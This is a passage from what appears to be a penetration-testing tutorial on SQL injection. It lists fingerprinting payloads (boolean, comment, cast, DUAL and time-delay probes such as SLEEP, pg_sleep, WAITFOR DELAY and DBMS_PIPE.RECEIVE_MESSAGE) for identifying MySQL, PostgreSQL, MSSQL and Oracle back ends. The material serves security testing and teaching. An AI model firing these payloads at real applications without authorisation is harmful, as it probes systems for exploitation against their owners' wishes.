If you have reached this section, it means you have already confirmed that there is an SQL injection vulnerability.

You might already know which SQL database the application uses, but if you don't, use the following payloads to help identify the database type.

Knowing the database type is important because it will determine which payloads you will use for the rest of your testing.

There are many different SQL databases, but some of the most popular ones are:

- MySQL / MariaDB
- PostgreSQL
- Microsoft SQL Server (MSSQL)
- Oracle

Here are some database-specific payloads to help identify which SQL database the application uses.

### MySQL / MariaDB

Comment/condition probe:
```
AND 1=1#
AND 1=1-- 
```

Timing probe:
```
AND SLEEP(5)
```

### PostgreSQL

Type/cast probe:
```
AND pg_sleep(5)
AND 1::int=1
```

### MSSQL (T-SQL)

Delay probe:
```
;WAITFOR DELAY '0:0:5'
```

### Oracle

Dummy-table probe:
```
AND (SELECT 1 FROM DUAL)=1
```

Timing probe:
```
AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=0
```

